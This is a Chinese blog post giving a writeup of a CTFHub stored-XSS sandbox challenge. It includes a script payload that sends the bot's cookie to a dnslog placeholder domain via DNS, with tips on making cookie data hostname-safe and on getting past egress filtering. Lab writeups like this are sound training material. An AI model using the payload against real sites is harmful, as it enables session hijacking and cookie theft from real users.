---
layout: post
title: CTFHub存储型XSS Writeup
date: "2026-12-01 18:35:00 +0800"
categories: [CTF, CTFHub, Web]
tags: [ctfhub, xss, web]
---

## 一、学习环境

- 靶机：CTFHub技能树XSS存储型
- 地址：http://challenge-4424e4067b116f3c.sandbox.ctfhub.com:10800
- 外带通道：dnslog.cn
- 本地环境：OWASP BWA，192.168.216.129

## 二、题目信息

- 平台：CTFHub
- 题型：Web，XSS
- 考点：存储型XSS、bot访问、DNS外带

## 三、解题思路

页面有一个Change name表单，POST提交后名字被存下来，之后任何人访问首页都会显示Hello, 你的名字，没有转义。

这就是存储型：payload存在服务端，不用诱导别人点链接，只要访问页面就会执行。

flag在bot的cookie里，思路同样是先存payload，再请bot访问首页，把cookie通过DNS带出来。

## 四、解题步骤

1、确认存储和转义。先POST一个普通名字，再GET首页，看到Hello, 你的名字，说明值被持久化了。

2、构造payload，只用双引号：

```
<script>new Image().src="http://"+document.cookie.replace(/[^a-zA-Z0-9]/g,"")+".你的dnslog域名/"</script>
```

3、POST提交。用form方式提交name参数，内容是上面这段脚本。

4、验证落地。GET首页，能在HTML里看到未转义的script标签，说明存进去了。

5、请bot访问。把首页地址提交到/submit，bot带着自己的cookie访问首页，脚本执行，发出DNS请求。

6、读dnslog记录，去掉非字母数字后还原成ctfhub{...}，提交即可。

## 五、踩坑记录

**坑一：POST后没看到payload**

现象：提交后GET首页还是默认名字。

原因：POST返回302跳转，必须重新GET才能看到存储结果。

解决：提交完再请求一次首页，检查HTML里有没有自己写的脚本。

**坑二：以为存到cookie里**

现象：担心bot环境拿不到自己的数据。

原因：这类题一般把名字存在服务端会话或全局表里，不是存在浏览器cookie。

解决：用另一个浏览器或无cookie的请求验证，能看到内容就说明是服务端存储。

**坑三：外带没反应**

现象：提交给bot后dnslog空。

原因：cookie里带花括号和分号，直接拼进域名不合法；或者脚本没执行。

解决：先用replace清理，再确认页面里payload是原样渲染的，不是被转义。

## 六、问题与解答

**问：存储型和反射型的区别。**

答：payload存放位置不同。反射型在URL里，要点链接；存储型在服务端，访问页面就触发，影响面更大。

**问：为什么存储型危害更大。**

答：不需要诱导点击，管理员或bot只要正常访问就会中招，常见于留言板、昵称、评论。

**问：为什么用replace处理cookie。**

答：DNS主机名只允许字母数字和连字符，cookie里的花括号、分号、等号会让请求失败。

**问：为什么选DNS而不是HTTP回调。**

答：DNS只依赖解析，不受出网策略影响，稳定性最好，也方便读取记录。

## 七、总结

1、存储型三步：存进去、验证没转义、请bot访问。
2、POST之后一定要重新GET，确认数据真的落在页面上。
3、外带数据要清理成合法主机名。
4、DNS外带是目前最稳的通道，适合没有公网监听条件的情况。
